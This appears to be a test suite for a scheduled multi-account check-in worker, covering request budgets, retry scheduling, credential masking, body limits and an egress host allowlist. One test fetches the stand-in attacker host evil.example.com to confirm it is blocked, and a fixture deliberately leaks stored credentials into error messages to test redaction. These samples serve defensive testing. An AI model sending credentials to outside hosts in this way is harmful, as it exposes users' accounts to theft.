  const fetchTracked = trackedFetch(budget, ["copilot.tencent.com"]);
  await assert.rejects(() => fetchTracked("https://evil.example.com/x"), /禁止的请求域名/);
  assert.equal(budget.used, 0, "被拦下的请求不该记账，它根本没发出去");
});

// 白名单为空时必须**拒绝一切**，而不是"没有名单就等于全放行"。
// 这个方向不能反：fail-open 的表现是部署成功、测试全绿、运行时静默把凭据
// 交给任意域名 —— 没有任何一处会响。
test("出口白名单为空时拒绝一切出站（fail-closed，不是放行）", async () => {
  const budget = makeBudget(45);
  const blocked = trackedFetch(budget, []);
  await assert.rejects(() => blocked("https://anything.example/x"), /白名单/);
  assert.equal(budget.used, 0, "被拒绝的请求根本没发出去，不该记账");
});

// "忘了写 hosts"这个形态不报错、也不会让任何测试变红，只会静默摘掉上面那道闸。
// 所以守住它的那条自检，本身必须被测试咬住 —— 否则它也是个摆设。
test("注册表自检：没声明 hosts 或 hosts 为空一律挡住", () => {
  const ok = {
    id: "demo", name: "示例", config: [], creds: [],
    hosts: ["a.example"],
    schedule: { backoff: [] },
    uidOf: () => "u",
    steps: [{ id: "s", label: "步", cost: 1, async run() { return { status: "ok" }; } }],
  };
  assert.doesNotThrow(() => checkToolContract(ok), "合规的工具不该被自检挡住");
  assert.throws(() => checkToolContract({ ...ok, hosts: [] }), /hosts/, "空 hosts 必须挡住");
  assert.throws(() => checkToolContract({ ...ok, hosts: undefined }), /hosts/, "没声明 hosts 必须挡住");
  // schedule 整块缺失时要报"必须声明 schedule"，而不是一个读不到 backoff 的 TypeError
  const noSched = { ...ok };
  delete noSched.schedule;
  assert.throws(() => checkToolContract(noSched), /必须声明 schedule/);
});

// 账本只记外部 HTTP：KV 走 Cloudflare 自家每天 1000 次的独立额度，不参与闸门。
// 这条不变量不需要计数器来证明 —— 「KV 操作不增加 budget.used」本身就是它的全部内容，
// 而 budget 里已不存在任何 KV 计数器（没有可断言的读数，只有 fits/charge 这条通路）。
test("账本只算外部请求：跑一轮真实调度，used 精确等于发生的 fetch 次数", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATB3");
  seedAccount(kv, "SEATB4");
  const budget = makeBudget(45);
  kv.calls.length = 0;
  await runTick({ env, budget, tools: TOOLS, trigger: "manual", now: cst(10) });
  // 夹具工具 hosts 为空、不打上游，所以外部请求必须是 0 —— 而这一轮碰了上百次 KV。
  // 这正是「两个池子」的关键行为：KV 用量再多也不该动外部请求的额度。
  assert.equal(budget.used, 0, "不联网的夹具不该产生任何外部请求");
  assert.ok(kv.calls.length > 0, "这一轮确实该碰 KV");
});

test("配置未完成的工具被整体跳过；补齐后同一年号即可执行", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATB5");
  kv.store.delete("v1:tool:fix"); // 必填的 portal 缺失

  const blocked = await tick(env, {}).run();
  assert.equal(blocked.ran, 0);
  assert.equal(blocked.plan[0].skipped, "配置未完成");
  assert.equal(kv.calls.filter((c) => c === "get").length, 2, "跳过时只该读一次配置 + 一次停用标记；多了就是在逐账号读");

  kv.store.set("v1:tool:fix", JSON.stringify({ portal: "cn", timeoutSec: "15" }));
  assert.equal(firstAccount(await tick(env, {}).run()).status, "claimed");
});

test("dependsOn 未满足的步骤不执行", async () => {
  const tools = [{
    ...FIX,
    steps: [
      { id: "a", label: "甲", cost: 4, async run() { return { status: "error", message: "上游炸了" }; } },
      { id: "b", label: "乙", cost: 4, dependsOn: ["a"], async run() { throw new Error("不该被执行"); } },
    ],
  }];
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATC1");
  const result = firstAccount(await tick(env, { tools }).run());
  assert.deepEqual(result.steps.map((s) => s.status), ["error", "skipped"]);
  assert.ok(result.steps[1].message.includes("依赖未满足"));
});

test("真·空转的轮次（一步都没跑成）不刷新 lastAt、不计入当日次数", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATE1");
  const now = cst(10);

  // 额度只够第一步（cost 4）的一半 → 账号在进管线前就被拦掉。
  // KV 不占额度，这条边界只能用外部请求额度来造。
  const round1 = firstAccount(await tick(env, { now, limit: 2 }).run());
  assert.equal(round1.status, "deferred");
  const after = schedOf(schedEntry(kv, "SEATE1"));
  assert.equal(after.attempts, 0, "空转不该烧掉当日次数");
  assert.equal(after.lastAt, 0, "空转不该刷新 lastAt");

  // 过 90 秒锁的 TTL 之后，下一轮直接就能跑完，不需要再等 minIntervalSec
  const round2 = firstAccount(await tick(env, { now: now + 120, limit: 45 }).run());
  assert.equal(round2.status, "claimed");
  assert.equal(schedEntry(kv, "SEATE1").attempts, 1, "真干活的那轮才计数");
});

test("部分完成的轮次计入次数，剩余步骤在下一个 tick 间隔续跑", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATE4");
  const now = cst(10);
  const tools = [httpTool([httpStep("claim", 4), httpStep("survey", 20)])];
  const stub = stubUpstream({ "GET /claim/0": { payload: { ok: true } } });
  try {
    const round1 = firstAccount(await tick(env, { now, limit: 5, tools }).run());
    assert.equal(round1.status, "deferred");
    assert.equal(round1.steps[0].status, "claimed");
    assert.equal(schedEntry(kv, "SEATE4").attempts, 1, "跑成了一步就算一次");
    assert.equal(schedEntry(kv, "SEATE4").lastAt, now);

    // 生产里 tick 间隔就是 30 分钟，正好等于 minIntervalSec
    const round2 = firstAccount(await tick(env, { now: now + 1800, limit: 45, tools }).run());
    assert.equal(round2.status, "claimed");
    assert.equal(round2.steps[0].reused, true, "已完成的 claim 不该重跑");
    assert.equal(round2.steps[1].status, "claimed");
  } finally { stub.restore(); }
});

test("顺延的剩余步骤在下一轮立即接续，不被 minIntervalSec 挡住", async () => {
  // 真实运行时才暴露的问题：claim 跑成 → lastAt 被刷新 → 30 分钟间隔闸把整个账号挡住，
  // 于是 survey 永远接不上。minIntervalSec 是防"反复重试失败账号"的，不该防"接着做没做完的活"。
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATR1");
  const now = cst(10);
  const tools = [httpTool([httpStep("claim", 4), httpStep("survey", 20)])];
  const stub = stubUpstream({ "GET /claim/0": { payload: { ok: true } } });
  try {
    const round1 = firstAccount(await tick(env, { now, limit: 5, tools }).run());
    assert.equal(round1.status, "deferred");
    assert.equal(schedOf(schedEntry(kv, "SEATR1")).resumable, true, "有剩余步骤就该标记可接续");

    // 只过 2 分钟 —— 远小于 minIntervalSec 的 30 分钟
    const round2 = firstAccount(await tick(env, { now: now + 120, limit: 45, tools }).run());
    assert.equal(round2.status, "claimed", "剩余步骤应被接续，而不是报「无到期账号」");
    assert.equal(round2.steps[0].reused, true);
    assert.equal(schedOf(schedEntry(kv, "SEATR1")).resumable, false, "全部做完后清除接续标记");
  } finally { stub.restore(); }
});

test("登录失效不标记为可接续，避免每轮白打", async () => {
  const tools = [{
    ...FIX,
    steps: [{ id: "a", label: "甲", cost: 4, async run() { return { status: "login_required", message: "401" }; } }],
  }];
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATR2");
  const now = cst(10);
  await tick(env, { now, tools }).run();
  assert.equal(schedOf(schedEntry(kv, "SEATR2")).resumable, false);
  assert.equal((await tick(env, { now: now + 120, tools }).run()).ran, 0, "等人来修，不自动重试");
});

test("真正跑过但失败的账号仍受 minIntervalSec 约束，不会每轮重试", async () => {
  const tools = [{ ...FIX, steps: [{ id: "a", label: "甲", cost: 4, async run() { return { status: "error", message: "上游 500" }; } }] }];
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATE2");
  const now = cst(10);

  assert.equal(firstAccount(await tick(env, { now, tools }).run()).status, "error");
  assert.equal(schedEntry(kv, "SEATE2").lastAt, now, "跑过就该刷新 lastAt");
  assert.equal(schedEntry(kv, "SEATE2").attempts, 1);
  assert.equal((await tick(env, { now: now + 60, tools }).run()).ran, 0, "间隔未到，不该重试");
  assert.equal(firstAccount(await tick(env, { now: now + 1800, tools }).run()).status, "error", "间隔到了就该再试");
});

test("全部做完但没有领取到东西 → already，不是 claimed", async () => {
  const tools = [{ ...FIX, steps: [{ id: "a", label: "甲", cost: 4, async run() { return { status: "already", message: "今日已领" }; } }] }];
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATC2");
  assert.equal(firstAccount(await tick(env, { tools }).run()).status, "already");
});

test("多账号：预算耗尽时后面的账号顺延，不报错", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATD1");
  seedAccount(kv, "SEATD2");
  seedAccount(kv, "SEATD3");
  // 额度只够两个账号各 6 笔 → 第三个必须顺延。账本只算外部 HTTP，
  // 所以边界要靠 httpStep 真发请求来造，不能再靠 KV 写入把 used 抬起来。
  const tools = [httpTool([httpStep("claim", 6)])];
  const stub = stubUpstream({ "GET /claim/0": { payload: { ok: true } } });
  try {
    const summary = await tick(env, { limit: 13, tools }).run();
    const statuses = summary.plan[0].accounts.map((a) => a.status);
    assert.equal(statuses[0], "claimed");
    assert.ok(statuses.slice(1).includes("deferred"), `应至少有一个被顺延，实际 ${statuses.join(",")}`);
    assert.ok(summary.budget.used <= 13, `绝不能超预算，实际 ${summary.budget.used}`);
  } finally { stub.restore(); }
});

// ═══════════ 审核结论的回归断言 ═══════════

test("[P0-1] 缺 content-length 的请求体不读、直接 413", async () => {
  const res = await hit("/account/fix/new", {
    method: "POST", env: envFor(fakeKv()), omitLength: true,
    body: form(NEW_BODY),
  });
  assert.equal(res.status, 413);
});

test("[P0-1] content-length 超上限时在读体之前就拒掉", async () => {
  const res = await hit("/account/fix/new", {
    method: "POST", env: envFor(fakeKv()),
    headers: { "content-length": String(70 * 1024) },
    body: form(NEW_BODY),
  });
  assert.equal(res.status, 413);
});

test("[P0-1] 非 urlencoded 的请求体被拒", async () => {
  for (const type of ["text/plain", "multipart/form-data; boundary=x"]) {
    const res = await hit("/account/fix/new", {
      method: "POST", env: envFor(fakeKv()),
      headers: { "content-type": type }, body: form(NEW_BODY),
    });
    assert.equal(res.status, 413, type);
  }
});

test("[P0-1] 平台未配置时连请求体都不读", async () => {
  const request = new Request("https://checkin.test/account/fix/new", {
    method: "POST",
    headers: { "content-type": "application/x-www-form-urlencoded", "content-length": "20" },
    body: form(NEW_BODY),
  });
  const response = await worker.fetch(request, { CHECKIN_KV: fakeKv() });
  assert.equal(response.status, 500);
  await response.text();
  assert.equal(request.bodyUsed, false, "未配置 PASSWORD 时不该消耗请求体");
});

fixtureTest("[P1-2] 编辑时换掉凭据导致 uid 变了：被拒，键与记录不脱钩", async () => {
  // uid 现在只有一个来源（uidOf），而这个夹具的 uidOf 取的正是 seatId ——
  // 所以"改 seatId"就等于"改 uid"，内核必须认出这是换身份而不是改备注。
  // 拒绝的依据不是"字段被保护"，而是算出来的 uid 与本页 uid 不是同一个。
  const kv = fakeKv(); const env = envFor(kv);
  await createAccount(env, kv);
  const res = await hit("/account/fix/ABCD1234/edit", {
    method: "POST", env, body: form({ pwd: PASSWORD, label: "甲", session: "", plan: "pro", seatId: "WXYZ9999" }),
  });
  assert.equal(res.status, 409);
  assert.deepEqual([...kv.store.keys()], ["v1:acct:fix:ABCD1234"], "被拒的编辑不许留下半个账号或新键");
  assert.equal(JSON.parse(kv.store.get("v1:acct:fix:ABCD1234")).cred.seatId, "ABCD1234", "凭据不该被改掉");
  assert.match(res.text, /不是同一个|不可修改/, `要说清为什么被拒：${res.text.match(/<div class="err">[^<]*/)?.[0] ?? "没看到错误文案"}`);
  // 反过来：凭据原样重交、只改备注名，必须放行。
  // 这条比"没动凭据就不重算"更值得断言 —— 必填非敏感字段（这里的 seatId 与 plan）
  // 编辑时不能留空，所以每次编辑都必然重算一遍 uidOf；它算出同一个 uid 就该顺利通过。
  // （真正"没动凭据就不重算"的那条路径由三家真实工具的 secret 字段走，
  //   敏感字段留空 = 保持原值，credTouched 为假，压根不调 uidOf。）
  const ok = await hit("/account/fix/ABCD1234/edit", {
    method: "POST", env, body: form({ pwd: PASSWORD, label: "改个名", session: "", code: "", plan: "pro", seatId: "ABCD1234" }),
  });
  assert.equal(ok.status, 303, `凭据原样重交不该被挡：${ok.text.slice(0, 300)}`);
  assert.equal(JSON.parse(kv.store.get("v1:acct:fix:ABCD1234")).label, "改个名");
  assert.equal(JSON.parse(kv.store.get("v1:acct:fix:ABCD1234")).cred.session, SECRET_VALUE, "敏感字段不该被清空");
});

test("[P1-3] 9–12 位短凭据整串隐藏", () => {
  for (const len of [8, 9, 10, 12]) {
    const masked = maskSecret("1".repeat(len));
    assert.equal(masked.includes("1"), false, `${len} 位凭据泄露了字符`);
  }
  assert.equal(maskSecret("1234567890123"), "1234••••••••0123");
});

test("[P1-4] 编辑留空不会把 select 悄悄改回 default", () => {
  const fields = [{ key: "portal", label: "接入点", type: "select", required: true, default: "cn", options: ["cn", "sg"] }];
  const editing = coerceFields(fields, new URLSearchParams({ portal: "" }), { editing: true });
  assert.deepEqual(editing.values, {}, "编辑留空必须什么都不写");
  const creating = coerceFields(fields, new URLSearchParams({ portal: "" }));
  assert.equal(creating.values.portal, "cn", "新建时 default 仍生效");
});

test("[P1-4] 可选非敏感字段能被明确清空", () => {
  const fields = [{ key: "note", label: "备注", type: "text" }];
  const cleared = coerceFields(fields, new URLSearchParams({ note: "" }), { editing: true });
  assert.equal(cleared.values.note, "");
});

fixtureTest("[P1-5] 损坏记录可见、可删，且不会把整页拖成 500", async () => {
  const env = envFor(fakeKv());
  const kv = env.CHECKIN_KV;
  kv.store.set("v1:acct:fix:BADJSON", "{not json");
  kv.store.set("v1:acct:fix:BADSHAPE", "123");

  const page = await authed("/tool/fix", env);
  assert.equal(page.status, 200);
  assert.ok(page.text.includes("BADJSON") && page.text.includes("BADSHAPE"), "坏记录必须看得见，否则既看不见又删不掉");
  assert.ok(page.text.includes("记录损坏"));

  for (const uid of ["BADJSON", "BADSHAPE"]) {
    const del = await hit(`/account/fix/${uid}/delete`, { method: "POST", env, body: form({ pwd: PASSWORD }) });
    assert.equal(del.status, 303);
    assert.equal(kv.store.has(`v1:acct:fix:${uid}`), false, `${uid} 删不掉`);
  }
});

fixtureTest("[P1-6] 首页子请求数与账号数无关", async () => {
  const costWith = async (n) => {
    const kv = fakeKv(); const env = envFor(kv);
    seedConfig(kv);
    for (let i = 0; i < n; i += 1) {
      kv.store.set(`v1:acct:fix:SEAT${String(i).padStart(4, "0")}`, JSON.stringify({ label: "x", cred: { seatId: "s" }, updatedAt: 1 }));
    }
    kv.calls.length = 0;
    const res = await authed("/", env);
    return { calls: kv.count, status: res.status, text: res.text };
  };
  const one = await costWith(1);
  const many = await costWith(41);
  assert.equal(one.status, 200);
  assert.equal(many.status, 200);
  // 真正的不变量是"成本不随账号数增长"，而不是某个魔法数字
  assert.equal(many.calls, one.calls, `41 账号花 ${many.calls} 次，1 账号花 ${one.calls} 次 —— 又变成线性了`);
  // 上界 = 每工具 3 次（列账号 1 + 读调度索引 1 + 日志那页归并 1）+ 停用标记 1 次
  // = TOOLS.length * 3 + 1。写死数字会让"接第 3 家工具"变成一次假红。
  const bound = TOOLS.length * 3 + 2;   // +2：停用标记 1 + 首页预算读数 1
  assert.ok(one.calls <= bound, `首页成本 ${one.calls} 次，超过按工具数算的上界 ${bound}`);
  // 这些全是 KV 操作，各走 1000 那份额度；不再要求"远低于 50"。
  // 50 是外部 HTTP 的硬顶，首页一次都不发。
  assert.ok(one.calls < 100, `首页 ${one.calls} 次 KV 偏高，离 1000 的额度太近`);
  assert.ok(many.text.includes("0/41"), `卡片应显示今日完成进度 0/41，实际片段：${many.text.match(/今日完成[^<]*/)?.[0] ?? "未找到"}`);
});

fixtureTest("[P1-6] 调度索引读取也不随账号数增长", async () => {
  // KV 次数分两部分：
  //   · 枚举（列账号 + 读调度索引）= 每工具常数笔，**不随账号数变** ← 本条守这个
  //   · 每账号的固定开销（取锁、进度、凭据、收尾）= 随账号数线性增长，那是设计
  // 所以不能断言总额不变，要断言**每新增一个账号的边际成本是常数**，而不是随 N 变大。
  // 直接数桩上的调用次数 —— 内核的账本只记外部 HTTP，不再有 KV 计数器可用。
  const kvCostWith = async (n) => {
    const kv = fakeKv(); const env = envFor(kv);
    seedConfig(kv);
    for (let i = 0; i < n; i += 1) {
      kv.store.set(`v1:acct:fix:S${i}`, JSON.stringify({ label: "x", cred: { seatId: `S${i}` }, updatedAt: 1 }));
    }
    kv.calls.length = 0;
    await runTick({ env, budget: makeBudget(1000), tools: TOOLS, trigger: "manual", now: cst(10) });
    return kv.calls.length;
  };
  const one = await kvCostWith(1);
  const many = await kvCostWith(41);
  assert.ok(many > one, "账号多时确实要花更多 KV");
  // 每账号固定开销：取锁 2 + 读进度 1 + 读凭据 1 + 存/删进度 1 + 写运行日志 1 + 写请求记录 1 = 7
  // 加上枚举的常数笔。若这个斜率超过 7，说明某个账号读出了 O(N) 次记录。
  const per = (many - one) / 40;
  assert.ok(per <= 7,
    `每新增一个账号要多花 ${per.toFixed(1)} 次 KV，超过 7 —— 某个环节在按账号数放大`);
});

fixtureTest("[P1-6] 工具页按 list+get 取明细，但坏数据不炸", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  await createAccount(env, kv);
  assert.equal((await authed("/tool/fix", env)).status, 200);
});

test("[P2] 畸形百分号编码 → 404 而不是 500", async () => {
  assert.equal((await authed("/tool/%zz", envFor(fakeKv()))).status, 404);
});

test("[P2] 通过鉴权后，页面链接带的必须是那个正确的口令", async () => {
  const res = await hit("/help?pwd=WRONG", { env: envFor(fakeKv()), headers: { "x-pwd": PASSWORD } });
  assert.equal(res.status, 200);
  assert.ok(!res.text.includes("pwd=WRONG"), "错口令被传播进了链接");
  assert.ok(res.text.includes(`pwd=${PASSWORD}`));
});

fixtureTest("[P2] 无关路由上的 ?tool= 不参与校验", async () => {
  const env = envFor(fakeKv());
  assert.equal((await authed("/api/state?tool=fix", env)).status, 200);
  assert.equal((await authed("/?tool=whatever", env)).status, 200);
  assert.equal((await authed("/account/new?tool=fix", env)).status, 200);
});

fixtureTest("[P2] 工具页导航只列可见工具：hidden 的工具不占导航", async () => {
  const env = envFor(fakeKv());
  const page = await authed("/tool/fix", env);
  // 夹具是运行时注入的，TOOLS 里此刻还多了 fix；visibleTools 按当前 TOOLS 现场过滤
  for (const tool of visibleTools()) assert.ok(page.text.includes(tool.name), `${tool.name} 不在导航里`);
  for (const tool of TOOLS.filter((t) => t.hidden)) {
    assert.ok(!page.text.includes(tool.name), `hidden 工具「${tool.name}」不该出现在导航里`);
    assert.ok(!page.text.includes(`/tool/${tool.id}`), `hidden 工具「${tool.name}」的链接不该出现在导航里`);
  }
});

test("[P2] TOOLS 按 order 排序，且注册表拒绝保留字字段", () => {
  const orders = TOOLS.map((t) => t.order ?? 0);
  assert.deepEqual(orders, [...orders].sort((a, b) => a - b));
  const keys = TOOLS.flatMap((t) => [...(t.config || []), ...(t.creds || [])].map((f) => f.key));
  assert.ok(!keys.includes("pwd") && !keys.includes("label"), "有工具用了保留字字段");
});

test("分页 list 能取全（真实 KV 每 1000 键分页，shim 默认不分页会漏测）", async () => {
  const kv = fakeKv({ pageSize: 10 });
  for (let i = 0; i < 25; i += 1) kv.store.set(`v1:acct:fix:S${i}`, "{}");
  const uids = await listUids(kv, "fix");
  assert.equal(uids.length, 25);
  assert.equal(kv.calls.filter((c) => c === "list").length, 3, "应恰好翻 3 页");
});

// ═══════════ 预算与调度的回归断言 ═══════════

function syntheticTool(id, steps) {
  return {
    id, name: id, order: 1, summary: "", config: [],
    creds: [{ key: "seatId", label: "席位", required: true }],
    schedule: { resetHour: 0, notBeforeHour: 0, minIntervalSec: 1800, maxDaily: 10, backoff: [5, 15] },
    hosts: [], uidOf: (ctx) => String(ctx.values.seatId || "").trim(),
    steps: steps || [{ id: "claim", label: "领取", cost: 4, async run() { return { status: "claimed", message: "ok", credits: 1 }; } }],
  };
}

async function tickWith(kv, tools, limit = 45, now = cst(10)) {
  const budget = makeBudget(limit);
  if (kv.advanceTo) kv.advanceTo(now * 1000); // 虚拟时钟要跟着走，否则 90 秒的锁永不过期
  const env = { ...envFor(kv) };
  return { budget, summary: await runTick({ env, budget, tools, trigger: "manual", now }) };
}

test("[P0-1] 调度枚举与账号数无关：3 工具 × 16 账号不撞 50 硬顶", async () => {
  const kv = fakeKv();
  const tools = ["fix", "t2", "t3"].map((id) => syntheticTool(id));
  for (const t of tools) {
    kv.store.set(`v1:tool:${t.id}`, "{}");
    for (let i = 0; i < 16; i += 1) {
      kv.store.set(`v1:acct:${t.id}:S${i}`, JSON.stringify({ label: `S${i}`, cred: { seatId: `S${i}` }, createdAt: 1, updatedAt: 1 }));
    }
  }
  const { budget, summary } = await tickWith(kv, tools);
  // 夹具不联网，外部请求必须是 0 —— 而这一轮为了枚举与收尾碰了上百次 KV。
  // 两者各走各的额度，所以 KV 多少都不该影响 fits() 的判定。
  assert.equal(budget.used, 0, "夹具不联网，不该产生外部请求");
  assert.ok(summary.ran > 0, "一个账号都没跑到，说明枚举把整轮炸了");
});

test("[P0-2] 调度回写状态不会覆盖用户中途提交的凭据", async () => {
  const kv = fakeKv();
  seedAccount(kv, "SEATC9");
  // steps 提成变量：一行里四层闭合的写法我数错过一次括号
  const clobberSteps = [{
    id: "claim", label: "领取", cost: 4,
    async run(ctx) {
      // 模拟调度跑这几秒里用户在界面换了新票据
      await saveAccount(ctx.env, "fix", {
        uid: "SEATC9", label: "new-label", values: { seatId: "SEATC9", session: "NEW-TOKEN" },
        existing: JSON.parse(kv.store.get("v1:acct:fix:SEATC9")),
      });
      return { status: "claimed", message: "ok" };
    },
  }];
  await tickWith(kv, [syntheticTool("fix", clobberSteps)]);
  const after = JSON.parse(kv.store.get("v1:acct:fix:SEATC9"));
  assert.equal(after.cred.session, "NEW-TOKEN", "调度把新凭据覆盖回了旧值");
  assert.equal(after.label, "new-label", "label 被回滚");
});

test("[P0-3] 损坏记录不参与调度，也不会被写回成僵尸", async () => {
  const kv = fakeKv();
  kv.store.set("v1:tool:fix", "{}");
  kv.store.set("v1:acct:fix:BROKEN", "{not json");
  const { summary } = await tickWith(kv, [syntheticTool("fix")]);
  assert.equal(kv.store.get("v1:acct:fix:BROKEN"), "{not json", "坏记录被调度器改写了");
  assert.equal(summary.plan[0].accounts[0].status, "error");
  assert.ok(summary.plan[0].accounts[0].message.includes("删除"));
});

test("[P1-4] 步骤实际消耗超过 cost 会被显式记下，不静默吸收", async () => {
  const kv = fakeKv();
  seedAccount(kv, "SEATD8");
  // cost 2、实际发 3 次外部请求 → 超支 1，必须被记下来而不是静默吸收。
  // 超支要拿 ctx.fetch 造：写 KV 不计入 used（那是另一个池子），
  // 用 ctx.kv.put 造出来的"超支"根本不存在。
  const greedy = [{
    id: "greedy", label: "贪婪步骤", cost: 2,
    async run(ctx) {
      for (let i = 0; i < 3; i += 1) await ctx.fetch(`https://${HOST_FIX}/greedy/${i}`, {});
      return { status: "claimed", message: "ok" };
    },
  }];
  const stub = stubUpstream({ "GET /greedy/0": { payload: { ok: true } } });
  try {
    const { summary } = await tickWith(kv, [httpTool(greedy)]);
    assert.equal(summary.plan[0].accounts[0].steps[0].over, 1, "超支未被记录");
  } finally { stub.restore(); }
});

test("[加固] 空 uid 不会静默造出畸形键", async () => {
  const kv = fakeKv();
  await assert.rejects(
    () => saveAccount(envFor(kv), "fix", { uid: "", values: { seatId: "X" } }),
    /非空 uid/,
  );
  assert.equal([...kv.store.keys()].filter((k) => k.endsWith(":")).length, 0, "写出了以冒号结尾的畸形键");
});

test("[P1-4] 账本耗尽时 ctx.fetch 拒答，而不是让第 51 次请求炸掉整轮", async () => {
  const budget = makeBudget(1);
  budget.charge(1);
  await assert.rejects(
    () => trackedFetch(budget, ["ok.example.com"])("https://ok.example.com/x"),
    /额度已用尽/,
    "拒答文案要说清是「外部请求额度」，不是笼统的「预算」",
  );
  // KV 的写入完全不经过 fits()：budget 里没有 KV 计数器，闸门只被 charge 触发。
  // 所以「KV 用量吃掉外部请求额度」这件事在结构上已经不可能发生 ——
  // 这条断言守的就是这个结构性事实：额度还剩 2 笔时，闸门对任何 n 都放行。
  const b2 = makeBudget(2);
  assert.equal(b2.fits(2), true, "额度未用尽时闸门必须放行");
  b2.charge(2);
  assert.equal(b2.fits(1), false, "额度用尽后必须拒答，与 KV 无关");
});

// 账号级 KV 帧（取锁 2 + 进度 + 凭据 + 收尾）不参与闸门，「账号框架开销纳入预约」
// 这个机制不存在。留下的不变量是：
// **额度耗尽时后面的账号顺延，且账本不越限** —— 用真发外部请求的夹具来造边界。
test("[P1-5] 额度耗尽时后面的账号顺延，账本不越限", async () => {
  const kv = fakeKv();
  seedConfig(kv);
  for (let i = 0; i < 12; i += 1) seedAccount(kv, `SEATE${i}`);
  const tools = [httpTool([httpStep("claim", 6)])];
  const stub = stubUpstream({ "GET /claim/0": { payload: { ok: true } } });
  try {
    // 额度只够两个账号（12 < 13 < 18）→ 第三个起必须顺延
    const { budget, summary } = await tickWith(kv, tools, 13);
    assert.ok(budget.used <= 13, `账本花到 ${budget.used}，越过了自设上限 13`);
    assert.ok(summary.plan[0].accounts.some((a) => a.status === "deferred"), "后面的账号应被顺延");
  } finally { stub.restore(); }
});

test("[P1-7] 有步骤没打上游时就标记可接续", async () => {
  const kv = fakeKv();
  seedAccount(kv, "SEATF1");
  const tools = [syntheticTool("fix", [
    { id: "a", label: "甲", cost: 4, async run() { return { status: "deferred", message: "装不下" }; } },
    { id: "b", label: "乙", cost: 4, dependsOn: ["a"], async run() { return { status: "claimed", message: "ok" }; } },
  ])];
  await tickWith(kv, tools);
  assert.equal(schedEntry(kv, "SEATF1").resumable, true);
});

test("[P1-8] 未识别状态不会被当成「今天已结」而上闩", async () => {
  const kv = fakeKv();
  seedAccount(kv, "SEATF2");
  // 用真·不认识的状态：这类值一旦被聚合成 already，当天就再也不重试
  const tools = [syntheticTool("fix", [{ id: "a", label: "甲", cost: 4, async run() { return { status: "mystery", message: "上游给了个没见过的值" }; } }])];
  const now = cst(10);
  const first = await tickWith(kv, tools, 45, now);
  assert.equal(planOf(first.summary).accounts[0].status, "error", "未识别状态被聚合成 already 就会当天不再重试");
  const again = await tickWith(kv, tools, 45, now + 1800);
  assert.equal(again.summary.ran, 1, "30 分钟后应重试");
});

test("[P1-9] 单步 cost 超过上限时报「永远排不进」，不是无限静默顺延", async () => {
  const kv = fakeKv();
  seedAccount(kv, "SEATG1");
  const tools = [syntheticTool("fix", [{ id: "huge", label: "巨步", cost: 60, async run() { throw new Error("不该执行"); } }])];
  const { summary } = await tickWith(kv, tools);
  const step = summary.plan[0].accounts[0].steps[0];
  assert.equal(step.unreachable, true);
  assert.ok(step.message.includes("永远排不进"), step.message);
});

test("[P2] 可接续的账号不受 maxDaily 挡，顺延不烧配额", async () => {
  const kv = fakeKv();
  seedAccount(kv, "SEATG2");
  seedSched(kv, "SEATG2", { attempts: 10, attemptsDate: logicalDay(0, cst(10)), resumable: true, lastStatus: "deferred" });
  const { summary } = await tickWith(kv, [syntheticTool("fix")]);
  assert.equal(summary.ran, 1, "可接续的账号不该被 maxDaily 挡在门外");
});

test("[P2] 缺 KV 绑定时调度抛清晰提示，不是 TypeError", async () => {
  const budget = makeBudget(45);
  await assert.rejects(
    () => runTick({ env: { PASSWORD }, budget, tools: [syntheticTool("fix")], now: cst(10) }),
    /缺少 KV 绑定/,
  );
});

fixtureTest("[测试保真度] scheduled 用计划时刻而非墙钟，凌晨触发也正确", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATH1");
  const logs = [];
  const orig = console.log;
  console.log = (...a) => logs.push(a.join(" "));
  try {
    // CST 03:00：FIX 的 notBeforeHour=8，应安静地不排队
    await worker.scheduled({ cron: "*/30 * * * *", scheduledTime: cst(3) * 1000 }, env);
    const early = logs.find((l) => l.startsWith("[checkin] {"));
    assert.ok(early, "应输出汇总");
    assert.equal(JSON.parse(early.replace("[checkin] ", "")).ran, 0);

    logs.length = 0;
    await worker.scheduled({ cron: "*/30 * * * *", scheduledTime: cst(10) * 1000 }, env);
    const late = logs.find((l) => l.startsWith("[checkin] {"));
    assert.equal(JSON.parse(late.replace("[checkin] ", "")).ran, 1);
  } finally {
    console.log = orig;
  }
});

// ═══════════ 运行日志 · 手动执行 · 测试按钮 ═══════════

// 泄漏夹具：把整份凭据塞进 message。三家真实站点的 401 响应体里带 token 是常规情况，
// 而内核 catch 的就是这种 error message，所以这不是编出来的极端形态。
const leakStep = (id = "claim") => ({
  id,
  label: "领取",
  cost: 4,
  async run(ctx) { throw new Error(`上游 401 body=${JSON.stringify(ctx.account.cred)}`); },
});
const PIN = "44321";                      // 5 位：WorkBuddy 短信码的形态，比旧的长度门槛还短
const credsFull = [
  { key: "seatId", label: "席位号", required: true },
  { key: "plan", label: "套餐", type: "select", options: ["free", "pro", "team"] },
  { key: "session", label: "会话票据", secret: true },
  { key: "code", label: "短信验证码", secret: true },
];
function seedFull(kv, uid) {
  seedConfig(kv);
  kv.store.set(`v1:acct:fix:${uid}`, JSON.stringify({
    label: `备注-${uid}`,
    cred: { seatId: uid, plan: "pro", session: SECRET_VALUE, code: PIN },
    createdAt: 1, updatedAt: 1,
  }));
}
const okStep = (message = "ok", credits = 1) => [{
  id: "claim", label: "领取", cost: 4, async run() { return { status: "claimed", message, credits }; },
}];
const leakyTool = (steps) => ({ ...syntheticTool("fix", steps), creds: credsFull });

// 账本分成两本：只有外部 HTTP 参与 fits() 闸门，KV 只计数。
// 于是"预算耗尽"这个场景**只能靠真的发外部请求来造**（夹具 run() 里不调
// fetch 就永远构造不出边界）。
//
// 给夹具一个会真发请求的步骤：它打上游需要 hosts 放行，所以配套的测试
